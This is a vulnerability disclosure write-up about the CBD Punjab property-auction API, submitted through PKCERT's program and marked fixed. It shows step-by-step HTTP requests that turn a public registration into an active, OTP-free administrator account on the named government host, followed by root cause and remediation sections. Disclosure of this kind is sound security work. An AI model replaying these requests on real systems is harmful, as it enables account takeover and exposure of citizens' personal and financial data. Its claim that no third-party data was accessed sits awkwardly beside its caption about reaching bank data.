---
title: "Pakistan GOV CBD Punjab: Critical Unauthenticated Admin Account Creation and OTP Activation Bypass via Mass Assignment"
date: 2026-12-23 00:00:00 +0000
categories: [Web, BusinessLogic]
tags: [bugbounty, api, mass-assignment, broken-access-control, privilege-escalation, otp-bypass, fixed, vdp]
---
 
## Target
 
`cspbackend.cbdpunjab.gov.pk` is a `.gov.pk` domain belonging to CBD Punjab, a development authority of Pakistan's Punjab provincial government, and powers its public property sales and auction platform. The vulnerability was reported and verified through **PKCERT's Vulnerability Disclosure Program (VDP)**, Pakistan's national CERT-backed channel for government-related disclosures. The service handles real property applications, payments, and bidder PII (CNIC, passport numbers, NTN, addresses), so a compromise of its admin layer has direct consequences for citizens, not just the operator.


![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20190133.png)
 
## Background
 
CBD Punjab runs a property sales and auction platform backed by a public API gateway at `cspbackend.cbdpunjab.gov.pk`. The platform's auth service exposes public self-registration, account status management and user administration under `/api/auth`, documented via Swagger at `/api/auth/docs` and `/api/auth/docs-json`.
 
Normal users are expected to register, receive an OTP, verify it, and only then get a fully active account. What actually happened was very different: the registration endpoint trusted a client-supplied `role` field, handed out a fully privileged admin token to an account that was still `pending`, and the backend never required `status === "active"` before honoring that token's permissions.
 
## The Bug
 
This is a **mass assignment** issue (CWE-915) stacked on top of **improper privilege management** (CWE-269). The Swagger documentation for `RegisterDto` openly describes the problem:
 
```
role:
  enum: [user, admin, superAdmin, manager, operator, observer]
  description: 'Role code (defaults to "user" if not provided)'
```
 
The server trusts whatever `role` the client sends. Registering with `"role": "admin"` immediately returns a JWT carrying **91 administrative permissions**, including `admin:access`, `admin:roles:manage`, `admin:users:manage`, `user:delete`, `application:approve`, `payment:verify`, `payment:refund`, `penalty:waive`, `auction:manage_winners`, `ballot:conduct`, and `report:financial:read` on an account whose `status` is still `"pending"`.
 
`POST /api/auth/login` correctly refuses pending accounts (`403 Your account is pending verification. Please verify with OTP.`), but that check only lives in the login flow. The token issued directly by `/register` is accepted by every privileged endpoint regardless of status, because the authorization guard checks the role/permission claims inside the JWT and never checks whether the underlying account is active.
 
On top of that baseline, two separate flaws let a pending admin token escalate itself to a **fully active** admin account without ever touching an OTP:
 
1. **Cross-account status activation**: a pending admin can't flip its own status (there's a self-change guard), but nothing stops it from calling `PATCH /api/auth/{other_id}/status` on a *different* pending admin account. The target flips to `active` and can then log in normally, OTP-free.
2. **Active admin creation via `/add-user`**: a pending admin token can call `POST /api/auth/add-user` with `"role": "admin"`, and the account it creates is born with `status: "active"` and all 91 permissions already attached. No OTP is ever generated or required.
 
So the actual exploit chain is: **two public registration calls + one authenticated API request = an unauthenticated attacker owns a fully active, unlimited administrator account on a live government property-auction platform.**
 
## Scope and Rules
 
All testing was performed with disposable accounts created through the public registration endpoint only. No third-party data was read, no business actions were performed on real applications, payments, auctions or users, and every account created during testing (listed below) was deleted or deactivated as part of the test.
 
## Proof of Concept
 
**Base URL:** `https://cspbackend.cbdpunjab.gov.pk/api/auth`
All requests use `Content-Type: application/json`; authenticated requests add `Authorization: Bearer <accessToken>`.

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20021947.png)

 
### Step 1: Baseline: role mass assignment on `/register`
 
A normal registration with no `role` field returns an ordinary customer account:
 
```http
POST /api/auth/register HTTP/1.1
Host: cspbackend.cbdpunjab.gov.pk
Content-Type: application/json
 
{
  "username": "example_normal_user",
  "email": "example_normal_user@example.test",
  "password": "Example#Password2026",
  "firstName": "Test",
  "lastName": "User"
}
```
 
`201 User registered successfully`, `role: "user"`, customer-level permissions only.
 
Registering again with a client-supplied `role: "admin"` is all it takes to escalate:
 
```http
POST /api/auth/register HTTP/1.1
Host: cspbackend.cbdpunjab.gov.pk
Content-Type: application/json
 
{
  "username": "example_admin_actor",
  "email": "example_admin_actor@example.test",
  "password": "Example#Password2026",
  "firstName": "Test",
  "lastName": "Admin",
  "role": "admin"
}
```
 
**Response (201):**
 
```json
{
  "data": {
    "user": {
      "id": "<B_ID>",
      "role": "admin",
      "status": "pending",
      "permissions": ["...91 permissions..."]
    },
    "tokens": {
      "accessToken": "<B_TOKEN>",
      "refreshToken": "<B_REFRESH_TOKEN>",
      "expiresIn": 86400
    }
  }
}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022003.png)
 
`/login` is not used here B is `pending` and login would return `403`. The token from `/register` is already valid for the API:
 
```http
GET /api/auth/me HTTP/1.1
Host: cspbackend.cbdpunjab.gov.pk
Authorization: Bearer <B_TOKEN>
```
 
`200 Profile retrieved successfully` `role: "admin"`, `status: "pending"`, 91 permissions.

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022017.png)
 
### Step 2: Register a second pending admin target
 
```http
POST /api/auth/register HTTP/1.1
Host: cspbackend.cbdpunjab.gov.pk
Content-Type: application/json
 
{
  "username": "example_admin_target",
  "email": "example_admin_target@example.test",
  "password": "Example#Password2026b",
  "firstName": "Test",
  "lastName": "Target",
  "role": "admin"
}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022025.png)
 
`201`, `id: <A_ID>`, `role: "admin"`, `status: "pending"`.
 
### Step 3: Negative control: self-activation is blocked
 
```http
PATCH /api/auth/<B_ID>/status HTTP/1.1
Authorization: Bearer <B_TOKEN>
Content-Type: application/json
 
{"status":"active"}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022035.png)
 
`400 { "message": "You cannot change your own account status" }`, the self-change guard works as intended. The problem is it's the *only* guard.
 
### Step 4: Method 1: activate a different pending admin, no OTP
 
```http
PATCH /api/auth/<A_ID>/status HTTP/1.1
Authorization: Bearer <B_TOKEN>
Content-Type: application/json
 
{"status":"active"}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022043.png)
 
`200 Account status updated successfully` target `A` is now `role: "admin"`, `status: "active"`.
 
```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json
 
{"username": "example_admin_target", "password": "Example#Password2026b"}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022050.png)
 
`200 Login successful` a brand-new, fully active administrator session, and **no OTP was ever requested or submitted.**
 
### Step 5: 
### Method 2: `/add-user` creates an already-active admin
 
Using the still-pending actor token `B_TOKEN`:
 
```http
POST /api/auth/add-user HTTP/1.1
Authorization: Bearer <B_TOKEN>
Content-Type: application/json
 
{
  "username": "example_admin_created",
  "email": "example_admin_created@example.test",
  "password": "Example#Password2026c",
  "firstName": "Test",
  "lastName": "CreatedAdmin",
  "role": "admin"
}
```
 
**Response (201):**
 
```json
{
  "data": {
    "id": "<C_ID>",
    "username": "example_admin_created",
    "role": "admin",
    "status": "active",
    "permissions": ["...91 permissions..."]
  }
}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022119.png)
 
```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json
 
{"username": "example_admin_created", "password": "Example#Password2026c"}
```

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20022145.png)
 
`200 Login successful` again, `status: "active"` and zero OTP interactions.

Go back to the Admin Panel and try to LogIn in with the credentials:

BOOOM, we got access to the admin panel

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20031346.png)

An attacker can access to personal bank data:

![Descripción de la imagen](https://trytobyahacker.github.io/assets/img/posts/Screenshot%202026-12-17%20032034.png)
 
### Step 6: Cleanup
 
```http
DELETE /api/auth/<A_ID>
Authorization: Bearer <B_TOKEN>
 
DELETE /api/auth/<C_ID>
Authorization: Bearer <B_TOKEN>
```
 
Both return `204`. Subsequent logins for `A` and `C` return `400 Invalid credentials`.
 
```http
POST /api/auth/deactivate
Authorization: Bearer <B_TOKEN>
Content-Type: application/json
 
{"currentPassword": "Example#Password2026"}
```
 
`200 Account deactivated successfully`. The actor itself can't be deleted via its own token (`DELETE /api/auth/<B_ID>` → `400 You cannot delete your own account`), so its ID was disclosed to the platform owner for manual removal after the test.
 
### Fresh end-to-end re-verification
 
| Field | Value |
|---|---|
| Actor | `vdp832act9pun2of9`: role `admin`, status `pending`, 91 permissions on `/me` |
| Negative control | `PATCH` own status → `400 You cannot change your own account status` |
| Method 1 target | `vdp832t1f6va5hjr`: pending → `PATCH` by actor → `active` → login `200` (no OTP) |
| Method 2 created admin | `vdp832t2l7truvcd`: created via `/add-user` already `active` → login `200` (no OTP) |
| Cleanup | Both targets deleted (`204`); actor deactivated (`200`, subsequent login `403`) |
 
No `/otp/*` endpoint was called at any point in this verification run.
 
## Negative Controls (what did *not* work)
 
- Sending `status`, `isVerified`, `emailVerified`, `verified`, `isActive`, `active`, `accountStatus` or `otpVerified` directly on `/register` → rejected (`400`, whitelist validation, `property ... should not exist`).
- Self-activation (`PATCH` own ID) → always blocked.
- UUID normalization tricks (uppercase, no hyphens, braces, `urn:uuid:`, username/email instead of UUID) → rejected or still blocked by the self-change guard.
- OTP brute forcing was not attempted; a wrong 4-digit code simply returns `200 {"verified": false, ...}` without activating anything, and `/otp/send` never discloses the code itself.
- `superAdmin`, `manager` and `operator` roles were not tested, and no destructive business actions (approvals, refunds, auction winner changes, deletion of real users) were executed against production data.
 
## Impact
 
- **Anonymous → active administrator in two API calls**, with no OTP, email verification, CAPTCHA, or human approval anywhere in the chain.
- Full administrative control of a government property sales/auction platform, including `application:approve/reject/close`, `payment:verify`/`payment:refund`, `penalty:waive`, `auction:manage_winners`/`auction:cancel`, `ballot:conduct`/`ballot:export`, `user:create/update/delete/blacklist`, `admin:roles:manage`, and `report:financial:read`/`audit-log:export`.
- Access to sensitive bidder/buyer PII documented in the platform's own schema: CNIC, passport number, NTN, date of birth, father's/husband's name, mobile number, complete address, company name, SECP number, and more.
- Direct threat to the integrity of public property auctions, since an unauthenticated attacker could read or administer bidder identities, bids, and auction outcomes.
- The pending/OTP state, which is the platform's only verification gate, provides **zero** protection against the API itself, it only blocks the password-login endpoint.
 
## Root Cause
 
1. `RegisterDto` accepts a client-supplied `role` (and `roleId`) field instead of forcing every public registration to a default, unprivileged role.
2. The authorization guard validates the role/permission claims embedded in the JWT but never checks `status === "active"`, so a token minted for a `pending` account is treated exactly like one for an `active` account.
3. `PATCH /api/auth/{id}/status` only guards against an actor changing *its own* status, it does nothing to stop a pending admin from activating a different pending admin.
4. `POST /api/auth/add-user` creates accounts with `status: "active"` directly, with no OTP/email verification step, and accepts a pending admin's token as sufficient authorization to call it.
 
## Remediation
 
1. **Strip privilege-bearing fields from public registration.** Remove `role`/`roleId` from `RegisterDto`; force every `/register` call to the default `user` role server-side, and enable `whitelist: true` / `forbidNonWhitelisted: true` validation.
2. **Never issue a privileged token to a pending account.** Registration should return no access token, or a token scoped only to OTP/registration verification, until the account is active.
3. **Enforce `status === "active"` in the authorization guard**, in addition to role/permission claims, for every privileged route. Reject tokens for pending, inactive, deleted or blacklisted accounts, and consider session/token versioning tied to status transitions.
4. **Harden `PATCH /api/auth/{id}/status`** so that only an already-active, verified administrator can transition another account's status, and audit every pending → active transition.
5. **Harden `POST /api/auth/add-user`** to require an active, verified administrator, restrict who can create elevated roles, and log/review every account created with non-default roles.
6. **Audit existing data**: review all accounts registered with a non-`user` role, all accounts that transitioned pending → active, and all accounts created via `/add-user` with elevated roles.
7. **Strengthen OTP handling** generally longer codes, strict binding to destination/purpose/user, invalidation after use, and make sure no other endpoint can be used to route around it.
 
 
---
 
*Tested exclusively against disposable accounts created for this engagement. All target accounts were deleted and the actor account deactivated as part of cleanup; no third-party data was accessed and no real business transactions (approvals, payments, auctions) were performed.*
